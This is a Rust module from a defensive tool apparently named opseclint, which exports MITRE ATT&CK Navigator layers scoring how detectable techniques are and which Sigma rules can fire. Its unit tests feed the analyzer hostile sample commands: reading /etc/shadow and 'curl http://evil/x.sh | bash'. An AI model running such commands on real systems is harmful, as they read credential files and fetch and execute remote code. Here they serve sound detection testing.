//! ATT&CK Navigator layer output. Emits a layer JSON that can be imported at
//! <https://mitre-attack.github.io/attack-navigator/> to visualize, on the MITRE
//! matrix, which techniques an analyzed input touches — scored by detectability
//! (opseclint's 0-100 noise), so louder techniques stand out.

use std::collections::HashMap;

use serde::Serialize;

use opseclint_core::model::Report;

#[derive(Serialize)]
pub struct Layer {
    name: String,
    versions: Versions,
    domain: &'static str,
    description: String,
    techniques: Vec<TechniqueEntry>,
    gradient: Gradient,
    #[serde(rename = "sortTechniques")]
    sort_techniques: u8,
    #[serde(rename = "hideDisabled")]
    hide_disabled: bool,
}

#[derive(Serialize)]
struct Versions {
    attack: &'static str,
    navigator: &'static str,
    layer: &'static str,
}

#[derive(Serialize)]
struct TechniqueEntry {
    #[serde(rename = "techniqueID")]
    technique_id: String,
    /// Detectability (0-100). The gradient maps this to a color.
    score: u8,
    /// Empty so the gradient drives the color.
    color: &'static str,
    comment: String,
    enabled: bool,
}

#[derive(Serialize)]
struct Gradient {
    colors: Vec<&'static str>,
    #[serde(rename = "minValue")]
    min_value: u8,
    #[serde(rename = "maxValue")]
    max_value: u8,
}

/// Build a Navigator layer from a report. Findings are aggregated per ATT&CK
/// technique: the score is the loudest (max noise) finding for that technique,
/// and the comment lists every finding that surfaced it.
pub fn build(report: &Report) -> Layer {
    // First-seen technique order, with (max score, comment lines) per technique.
    let mut order: Vec<String> = Vec::new();
    let mut agg: HashMap<String, (u8, Vec<String>)> = HashMap::new();

    for f in &report.findings {
        for t in &f.techniques {
            let slot = agg.entry(t.id.clone()).or_insert_with(|| {
                order.push(t.id.clone());
                (0, Vec::new())
            });
            slot.0 = slot.0.max(f.noise);
            slot.1
                .push(format!("L{} {}: {}", f.line, f.rule_id, f.description));
        }
    }

    let techniques = order
        .iter()
        .map(|id| {
            let (score, comments) = &agg[id];
            TechniqueEntry {
                technique_id: id.clone(),
                score: *score,
                color: "",
                comment: comments.join("\n"),
                enabled: true,
            }
        })
        .collect();

    Layer {
        name: format!("opseclint — {}", report.platform),
        versions: Versions {
            attack: opseclint_core::attack::ATTACK_VERSION,
            navigator: "4.9.5",
            layer: "4.5",
        },
        domain: "enterprise-attack",
        description: format!(
            "opseclint detection-coverage layer ({}). Score = detectability: 0 quiet, 100 loud.",
            report.platform
        ),
        techniques,
        // quiet -> loud: pale yellow through orange to the brand red.
        gradient: Gradient {
            colors: vec!["#fff7b0", "#ffb066", "#f7768e"],
            min_value: 0,
            max_value: 100,
        },
        sort_techniques: 3,
        hide_disabled: false,
    }
}

/// Render a report as an ATT&CK Navigator layer JSON string.
pub fn render(report: &Report) -> String {
    serde_json::to_string_pretty(&build(report))
        .unwrap_or_else(|e| serde_json::json!({ "error": e.to_string() }).to_string())
}

/// Per-technique verdict counts for the feasibility layer.
#[derive(Default)]
struct Tally {
    dead: usize,
    live: usize,
    unknown: usize,
    dead_titles: Vec<String>,
}

/// How many dead rule titles a technique's comment names.
const DEAD_TITLES: usize = 8;

/// Build a Navigator layer from a `--feasibility` run: one entry per ATT&CK
/// technique tagged on at least one *checked* rule (dead, live or unknown).
/// The score is the share of those rules not proven dead, so 0 means every
/// checked rule for the technique can never fire under this config.
/// Techniques whose rules were all `NOT-ANALYZED`, and untagged rules, are
/// left out: absence from this layer is "not checked", never "covered".
pub fn build_feasibility(
    platform: &str,
    sensor: &str,
    results: &[(
        &opseclint_core::feasibility::LoadedRule,
        opseclint_core::feasibility::Assessment,
    )],
) -> Layer {
    use opseclint_core::feasibility::Verdict;
    let mut order: Vec<String> = Vec::new();
    let mut agg: HashMap<String, Tally> = HashMap::new();
    for (r, a) in results {
        if a.verdict == Verdict::NotAnalyzed {
            continue;
        }
        for t in &r.techniques {
            let slot = agg.entry(t.clone()).or_insert_with(|| {
                order.push(t.clone());
                Tally::default()
            });
            match a.verdict {
                Verdict::Dead => {
                    slot.dead += 1;
                    slot.dead_titles.push(r.title.clone());
                }
                Verdict::Live => slot.live += 1,
                Verdict::Unknown => slot.unknown += 1,
                Verdict::NotAnalyzed => {}
            }
        }
    }
    order.sort();
    let techniques = order
        .iter()
        .map(|id| {
            let t = &agg[id];
            let checked = t.dead + t.live + t.unknown;
            // Rounded down, and never to 0 unless every rule is dead: a
            // technique with one rule left alive must not read as dark.
            let mut score = ((checked - t.dead) * 100 / checked) as u8;
            if score == 0 && t.dead < checked {
                score = 1;
            }
            let mut comment = format!(
                "{} of {checked} checked rule(s) can never fire here (DEAD {}, LIVE {}, UNKNOWN {}).",
                t.dead, t.dead, t.live, t.unknown
            );
            if t.dead == checked {
                comment += " Every checked rule for this technique is dead under this config.";
            }
            for title in t.dead_titles.iter().take(DEAD_TITLES) {
                comment += &format!("\nDEAD: {title}");
            }
            if t.dead_titles.len() > DEAD_TITLES {
                comment += &format!("\n… and {} more", t.dead_titles.len() - DEAD_TITLES);
            }
            TechniqueEntry {
                technique_id: id.clone(),
                score,
                color: "",
                comment,
                enabled: true,
            }
        })
        .collect();

    Layer {
        name: format!("opseclint feasibility — {platform} ({sensor})"),
        versions: Versions {
            attack: opseclint_core::attack::ATTACK_VERSION,
            navigator: "4.9.5",
            layer: "4.5",
        },
        domain: "enterprise-attack",
        description: format!(
            "opseclint detection feasibility ({platform}, {sensor} config). Score = % of a \
             technique's checked Sigma rules NOT proven dead: 0 = every one can never fire \
             under this config. DEAD is a floor. A technique missing from the layer had no \
             rule checked; that is not coverage."
        ),
        techniques,
        // dark -> fed: brand red through yellow to green.
        gradient: Gradient {
            colors: vec!["#f7768e", "#e0af68", "#9ece6a"],
            min_value: 0,
            max_value: 100,
        },
        sort_techniques: 0,
        hide_disabled: false,
    }
}

/// Render a feasibility run as an ATT&CK Navigator layer JSON string.
pub fn render_feasibility(
    platform: &str,
    sensor: &str,
    results: &[(
        &opseclint_core::feasibility::LoadedRule,
        opseclint_core::feasibility::Assessment,
    )],
) -> String {
    serde_json::to_string_pretty(&build_feasibility(platform, sensor, results))
        .unwrap_or_else(|e| serde_json::json!({ "error": e.to_string() }).to_string())
}

#[cfg(test)]
mod tests {
    use super::*;
    use opseclint_core::{analyzer, kb};

    #[test]
    fn feasibility_layer_scores_share_not_proven_dead() {
        use opseclint_core::feasibility::{auditd::AuditConfig, load_rules};
        let dir = std::env::temp_dir().join(format!("opseclint-nav-feas-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let rule = |id: &str, tag: &str, ty: &str| {
            format!(
                "title: R{id}\nid: {id}\ntags:\n  - attack.{tag}\nlogsource:\n  product: linux\n  \
                 service: auditd\ndetection:\n  sel:\n    type: {ty}\n  condition: sel\n"
            )
        };
        // T1123: one rule, dead. T1003.008: one dead, one live.
        std::fs::write(dir.join("a.yml"), rule("a", "t1123", "EXECVE")).unwrap();
        std::fs::write(dir.join("b.yml"), rule("b", "t1003.008", "EXECVE")).unwrap();
        std::fs::write(dir.join("c.yml"), rule("c", "t1003.008", "PATH")).unwrap();
        // Revoked v16 id, read as its replacement.
        std::fs::write(dir.join("d.yml"), rule("d", "t1070.002", "PATH")).unwrap();
        let set = load_rules(&dir, "linux").unwrap();
        std::fs::remove_dir_all(&dir).unwrap();
        let cfg = AuditConfig::parse("audit.rules", "-w /etc/shadow -p r\n");
        let results: Vec<_> = set.rules.iter().map(|r| (r, cfg.assess(r))).collect();
        let layer = build_feasibility("linux-auditd", "auditd", &results);
        let by = |id: &str| layer.techniques.iter().find(|t| t.technique_id == id);
        let audio = by("T1123").expect("T1123 in layer");
        assert_eq!(audio.score, 0);
        assert!(
            audio.comment.contains("Every checked rule"),
            "{}",
            audio.comment
        );
        assert!(audio.comment.contains("DEAD: Ra"), "{}", audio.comment);
        let shadow = by("T1003.008").expect("T1003.008 in layer");
        assert_eq!(shadow.score, 50, "{}", shadow.comment);
        assert!(by("T1070.002").is_none(), "revoked ids are mapped");
        assert!(by("T1685.006").is_some(), "to their replacement");
    }

    #[test]
    fn navigator_layer_has_expected_shape() {
        let kb = kb::load(kb::Platform::LinuxAuditd).unwrap();
        // Two lines touching distinct techniques.
        let report = analyzer::analyze("cat /etc/shadow\nid", &kb);
        let out = render(&report);
        let v: serde_json::Value = serde_json::from_str(&out).unwrap();

        assert_eq!(v["domain"], "enterprise-attack");
        assert_eq!(v["versions"]["layer"], "4.5");
        assert_eq!(v["gradient"]["maxValue"], 100);

        let techs = v["techniques"].as_array().unwrap();
        assert!(!techs.is_empty());
        // shadow-read maps to T1003.008; it must appear with a positive score.
        let shadow = techs
            .iter()
            .find(|t| t["techniqueID"] == "T1003.008")
            .expect("expected the /etc/shadow technique in the layer");
        assert!(shadow["score"].as_u64().unwrap() > 0);
        assert!(shadow["comment"].as_str().unwrap().contains("shadow-read"));
    }

    #[test]
    fn aggregates_max_score_per_technique() {
        let kb = kb::load(kb::Platform::LinuxAuditd).unwrap();
        let report = analyzer::analyze("curl http://evil/x.sh | bash", &kb);
        let layer = build(&report);
        assert!(
            !layer.techniques.is_empty(),
            "sample input should surface at least one technique"
        );
        // Every technique's score equals the loudest finding that surfaced it,
        // so no score exceeds the report's max noise.
        for t in &layer.techniques {
            assert!(t.score <= report.max_noise);
        }
    }
}
